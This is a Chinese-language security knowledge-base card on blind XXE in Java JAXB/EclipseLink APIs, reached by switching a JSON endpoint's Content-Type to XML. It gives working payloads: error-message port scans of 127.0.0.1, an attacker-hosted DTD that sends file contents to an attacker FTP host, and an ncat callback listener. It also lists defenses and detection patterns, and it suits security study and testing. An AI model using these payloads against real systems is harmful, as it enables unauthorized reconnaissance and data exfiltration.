---
id: web-generic-xxe-java-jaxb-eclipselink-error-oracle-portscan
title: Java JAXB/EclipseLink 盲 XXE 报错 oracle：JSON 接口改 Content-Type 为 application/xml 触发 XML 解析，按 UnmarshalException 内层异常文本做 http/https/ftp 端口扫描与文件存在性判定
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-jaxb-eclipselink-error-message-oracle-portscan
tags:
- xxe
- blind-xxe
- error-based
- oracle
- port-scan
- file-existence
- java
- jaxb
- eclipselink
- content-type
- json
- protocol-matrix
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1515
  verified_at: '2026-12-22T08:04:25+08:00'
  notes: 已对照原文全文与3张本地截图(PL 位置、Numbers 0-65535、Intruder 结果 8080 http/https 长度 814/647)核对：JSON 接口改 Content-Type 为 application/xml 触发 JAXB/EclipseLink UnmarshalException；http/https/ftp 协议矩阵全端口扫描按异常文本区分 Connection refused / Unrecognized DTD directive / Unrecognised SSL message；ncat OOB 验证 User-Agent Java/1.8.0_60；外部 DTD+FTP 实体按 FileNotFoundException 与 default root element foo 判文件存在性；均与原文一致；无译源/作者/公司名入卡；dedup 仅命中自身与 related。
url: /docs/web/generic/xxe/web-generic-xxe-java-jaxb-eclipselink-error-oracle-portscan/
draft: false
kb_aliases:
- Java JAXB 盲 XXE 报错 oracle
- EclipseLink XMLMarshalException
- UnmarshalException 盲 XXE
- Unrecognized DTD directive
- Unrecognised SSL message plaintext connection
- JSON 接口改 XML 报错端口扫描
- 盲 XXE 协议矩阵端口扫描
- 盲 XXE 报错判文件存在
- xxe parser error oracle
---

## 一句话结论

只收 JSON 的 REST 接口把 `Content-Type` 改成 `application/xml` 即可能被 Java 的 JAXB/EclipseLink 反序列化器按 XML 解析（响应抛 `javax.xml.bind.UnmarshalException` 并带 EclipseLink 内层异常文本）；当 XML 不回显任何实体内容时，把外部实体 `SYSTEM` 指向 `http://127.0.0.1:<port>/`（再配 `https://`、`ftp://` 协议矩阵）就能用异常文本差异盲扫端口——`Connection refused` 判关，`Unrecognized DTD directive '<!DOCTYPE >'...` 判端口有明文 HTTP 服务，`Unrecognised SSL message, plaintext connection?` 判端口开着但说明文（非 TLS）；再用外部 DTD 把 `file://` 内容拼进 FTP 实体，靠 `FileNotFoundException` 与 `A descriptor with default root element foo was not found in the project` 的差异判定文件是否存在，并用外部实体回连 ncat 监听端（`User-Agent: Java/...`）验证出网与识别 Java 栈。

## 原理

- **入口：Content-Type 切换触发 XML 解析**。接口原本收 JSON（`Content-Type: application/json`），把请求头改为 `application/xml;charset=UTF-8` 并发送 XML（如 `<?xml version="1.0" encoding="utf-8"?>`）后，响应从正常业务回复变成 `javax.xml.bind.UnmarshalException`（链接异常 `Exception [EclipseLink-25004] ... XMLMarshalException ... An error occurred unmarshalling the document`），随后还出现 `Unexpected EOF in prolog at [row,col {unknown-source}]: [3,0]`——说明服务端确实按 XML 解析请求体并调用 JAXB 反序列化（框架把解析异常原文返回给客户端）。
- **盲：实体内容不回显**。提交 `<!DOCTYPE test [<!ENTITY % a SYSTEM "file:///etc/passwd"> %a; ]>` 时只得到与 EOF 类似的普通错误，`/etc/passwd` 内容没有任何回显；因此内容外带要走 OOB 或“错误文本”通道。
- **端口扫描 oracle（外部实体即 SSRF）**：`<!DOCTYPE data SYSTEM "http://127.0.0.1:<port>/" [<!ELEMENT data (#PCDATA)>]><data>4</data>` 的根元素 DOCTYPE 外部标识符会先被解析器请求：
  - 端口关闭 → 内层异常 `...: Connection refused`；
  - 端口开放且为明文 HTTP 服务 → 解析器把 HTTP 响应体当 DTD 读取，抛 `Unrecognized DTD directive '<!DOCTYPE >'; expected ATTLIST, ELEMENT, ENTITY or NOTATION (or, for DTD++, TARGETNS) at [row,col,system-id]: [1,9,"http://127.0.0.1:8080/"]`（出现 `system-id` 回显被访问的 URL）；
  - 用 `https://127.0.0.1:<port>/` 去连一个说明文（非 TLS）的端口 → `Unrecognised SSL message, plaintext connection?`。
  - 三类错误文本互不相同，形成“关闭 / 明文 HTTP 开放 / 明文非 TLS 端口”的布尔+分类 oracle；同一端口换 http/https/ftp 三种协议可进一步推断服务类型。
- **协议矩阵与全端口扫描**：Burp Intruder 在 `http://127.0.0.1:§port§/`（以及 https/ftp 协议）处标 payload 位置，Payload 集为协议列表（HTTP、HTTPS、FTP）与数字端口 0–65535，共约 20 万请求；按响应长度排序找离群项，原文定位到 8080 的 http（长度 814）与 https（长度 647）两行，再逐一读异常文本确认端口开放且为明文。
- **OOB 验证出网与识别栈**：`<!DOCTYPE data SYSTEM "http://<攻击者>:8090/" ...>` 让解析器直接 HTTP 回连攻击者的 `ncat -lvkp 8090` 监听；收到的请求里 `User-Agent: Java/1.8.0_60` 暴露 Java 运行时版本，来源 IP 暴露目标出口地址（原文为一台云主机实例）。
- **文件存在性 oracle（外部 DTD + FTP 实体）**：主文档以 `<!ENTITY % asd SYSTEM "http://<攻击者>:8090/xxe_file.dtd"> %asd; %c;` 加载外部 DTD，DTD 为 `<!ENTITY % d SYSTEM "file:///var/www/web.xml">` 与 `<!ENTITY % c "<!ENTITY rrr SYSTEM 'ftp://<攻击者>:2121/%d;'>">`，文档引用 `&rrr;`。文件不存在时异常含 `(was java.io.FileNotFoundException) /var/www/index.html (No such file or directory)`；文件存在时解析器读到了内容并继续按 JAXB 反序列化，抛 `Exception Description: A descriptor with default root element foo was not found in the project`。两种错误文本不同，盲态下即可判定路径存在与否，也为进一步读文件（内容被当 XML/实体处理时报错）与 RCE 评估提供依据。
- **为什么成立**：JAXB/EclipseLink 反序列化链把底层 XML 解析异常（连接失败、DTD 语法错误、TLS 错误、FileNotFoundException、JAXB 上下文找不到描述符等）包装成 `UnmarshalException` 并透传给客户端；错误“种类”是目标状态的函数，于是无需数据回显即可当 oracle 用。业务接口不校验 Content-Type 是入口前提。

## 触发条件

- 接口/服务端按 `Content-Type` 选择反序列化器，且接受 `application/xml`（常见于 Java JAXB/EclipseLink 的 REST 接口；请求体会被 `Unmarshaller.unmarshal`）。
- 解析器允许 DOCTYPE 与外部实体/外部 DTD（JAXB 默认配置下常见）。
- 应用把 `UnmarshalException`/解析异常原文返回给客户端（框架错误页或业务错误响应）。
- 端口扫描：解析器所在主机能连到待测地址（本地 127.0.0.1 或内网 IP）。
- 文件存在判定/OOB：目标能出网访问攻击者 HTTP/FTP（或至少能回连攻击者）；文件可被 Web 进程读取。
- 若做端口扫描：知道/猜出目标地址（原文先扫 127.0.0.1；拿到内网 IP 后扫内网）。

## 利用步骤

1. **探入口**：把原 JSON 请求的 `Content-Type` 改为 `application/xml;charset=UTF-8`，body 换成最小 XML，观察响应是否出现 `javax.xml.bind.UnmarshalException` / `EclipseLink-25004` / `Unexpected EOF in prolog` 等 XML 解析错误。
2. **确认盲**：提交 `<!ENTITY % a SYSTEM "file:///etc/passwd">%a;` 类载荷，看响应是否只有普通解析错误、无文件内容（盲 XXE）。
3. **端口扫描（本地）**：用 `<!DOCTYPE data SYSTEM "http://127.0.0.1:§PORT§/">` 结构跑 Burp Intruder：payload 位置放端口（以及协议 `http/https/ftp` 列表），Payload 为 Numbers 0–65535；结果按 Length 排序找离群响应。
4. **判读 oracle**：`Connection refused` → 关闭；`Unrecognized DTD directive '<!DOCTYPE >'... at [row,col,system-id]: [1,9,"http://..."]` → 明文 HTTP 服务；`Unrecognised SSL message, plaintext connection?` → 该端口开着但不是 TLS。原文由此确认 8080 开放且为明文服务。
5. **OOB 验证出网**：攻击者 `ncat -lvkp 8090`，提交 `<!DOCTYPE data SYSTEM "http://<攻击者>:8090/">...`；看 ncat 是否收到 `GET /`、`User-Agent: Java/1.8.0_60` 及来源 IP（顺带识别 Java 栈与云出口）。
6. **文件存在性判定**：在攻击者 HTTP 服务放 `xxe_file.dtd`（`%d=file:///<路径>`、`%c` 定义 `ftp://<攻击者>:2121/%d;` 的通用实体 `rrr`），主 XML 引入该 DTD 并引用 `&rrr;`，按 `FileNotFoundException ... No such file or directory`（不存在）与 `A descriptor with default root element foo was not found in the project`（存在）区分。
7. **转向内网**：用 XXE 的 FTP 回连（见关联卡）拿到内网 IP/网段后，把第 3 步的目标换成该内网 IP 复扫端口。

## PoC

```http
POST /broken/api/confirm HTTP/1.1
Host: example.com
Content-Type: application/xml;charset=UTF-8

[{}]
```

```text
# 响应（说明服务端进入 XML 解析）
javax.xml.bind.UnmarshalException
 - with linked exception:
[Exception [EclipseLink-25004] (Eclipse Persistence Services): org.eclipse.persistence.exceptions.XMLMarshalException
Exception Description: An error occurred unmarshalling the document
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE data SYSTEM "http://127.0.0.1:515/" [
<!ELEMENT data (#PCDATA)>
]>
<data>4</data>
```

```text
# 关闭端口
Internal Exception: <host>: Connection refused
# 开放且为明文 HTTP 服务
Internal Exception: ...: Unrecognized DTD directive '<!DOCTYPE >'; expected ATTLIST, ELEMENT, ENTITY or NOTATION (or, for DTD++, TARGETNS)
 at [row,col,system-id]: [1,9,"http://127.0.0.1:8080/"]
# 用 https 连明文端口
Internal Exception: ...: Unrecognised SSL message, plaintext connection?
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE data SYSTEM "http://<攻击者IP>:8090/" [
<!ELEMENT data (#PCDATA)>
]>
<data>4</data>
```

```text
# 攻击者 ncat -lvkp 8090 收到
GET / HTTP/1.1
Cache-Control: no-cache
Pragma: no-cache
User-Agent: Java/1.8.0_60
Host: <攻击者>:8090
Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2
Connection: keep-alive
```

```xml
<!-- 文件存在性 oracle 主文档 -->
<?xml version="1.0" ?>
<!DOCTYPE a [
<!ENTITY % asd SYSTEM "http://<攻击者>:8090/xxe_file.dtd">
%asd;
%c;
]>
<a>&rrr;</a>
```

```dtd
<!-- xxe_file.dtd（托管在攻击者 HTTP 服务） -->
<!ENTITY % d SYSTEM "file:///var/www/web.xml">
<!ENTITY % c "<!ENTITY rrr SYSTEM 'ftp://<攻击者>:2121/%d;'>">
```

```text
# 文件不存在
Internal Exception: ...: (was java.io.FileNotFoundException) /var/www/index.html (No such file or directory)
# 文件存在（读到了内容，继续按 JAXB 反序列化时抛错）
Exception Description: A descriptor with default root element foo was not found in the project
```

说明：Burp Intruder 的 payload 位置截图见原文配图（`§515§` 在 `http://127.0.0.1:§515§/`；Numbers 0–65535 顺序生成；结果中 8080 的 http 长度 814、https 长度 647）。原文的 HTTP 请求在 POST 体直接放 `[{}]` 得到 UnmarshalException，说明服务端会尝试把非 XML 当 XML 反序列化。

## 变体与关联

- 同族「Java 错误消息 oracle」：[[web-generic-xxe-java-sax-error-message-oracle]]（Java SAX 解析器的 `must be well-formed` / `Invalid Http response` / `unknown protocol` 错误文本判文件存在与端口）。本卡是 JAXB/EclipseLink 反序列化栈，错误文本族不同（`UnmarshalException`/`XMLMarshalException`/`Unrecognized DTD directive`/`Unrecognised SSL message, plaintext connection?`），入口是 JSON 接口改 Content-Type，并加入 http/https/ftp 协议矩阵。
- 同族「XXE 按错误差异扫端口」：[[web-generic-xxe-external-entity-internal-port-scan]]（PHP/libxml 的 `Connection refused`/`I/O warning` 差异）。
- 同族「JSON 接口改 Content-Type 为 XML 触发解析」：[[web-generic-xxe-json-content-type-switch-local-dtd-docbookx-error-read]]（Flask 侧走本地 DTD 报错读文件）、[[web-generic-xxe-xml-endpoint-content-type-probe]]（未知端点按 Content-Type 差分探测是否解析 XML）。
- 报错回显带出文件内容的升级玩法：[[web-generic-xxe-system-id-protocol-error-file-exfil]]（文件内容嵌进 SYSTEM 标识符触发 `no protocol`/`unknown protocol` 回显）；无外网时 [[web-generic-xxe-local-dtd-error-based]]。
- 本题外带/内网发现：[[web-generic-xxe-ftp-oob-eprt-internal-ip-disclosure]]（FTP 回连 EPRT 泄露内网 IP/网段）、[[web-generic-xxe-java-ftp-oob-jdk-version]]（FTP 匿名 PASS 泄露 JDK 版本）、[[web-generic-xxe-ftp-userinfo-user-command-oob-exfil]]（FTP userinfo 外带）、通用链 [[web-generic-xxe-oob-exfil]]。
- 边界：解析异常被包装成通用错误（不回显原文）、解析器禁用 DOCTYPE/外部实体、Content-Type 白名单拒绝 XML、或出网被阻断（OOB/FTP 失败、文件判定仍可用但端口 oracle 只能到本机可连范围）时，本手法失效或受限。

## 检测与防御

- 禁用 JAXB/XML 解析器的 DTD 与外部实体：`Unmarshaller` 设置 `XMLConstants.ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` 为空串，或改用 `disallow-doctype-decl` 等安全配置；不要对用户可控的 XML 使用默认 EclipseLink `XMLContext`。
- 接口按 Content-Type 白名单严格路由：只声明支持 JSON 的端点应拒绝 `application/xml`，反之亦然；Content-Type 与 body 不一致直接 4xx。
- 错误处理：不要把 `UnmarshalException`/底层解析异常原文返回给客户端，统一错误响应并脱敏。
- 网络层：限制服务端出站与内网横向访问；监控对 127.0.0.1/内网大量不同端口的短时连接。
- 检测：请求体出现 `<!DOCTYPE`、`<!ENTITY %`、`SYSTEM "http://127.0.0.1` / 内网 IP、`SYSTEM "file://`；响应错误文本出现 `UnmarshalException`、`Unrecognized DTD directive`、`Unrecognised SSL message`、`FileNotFoundException`；同一来源对 0–65535 端口批量请求（Burp 特征）。
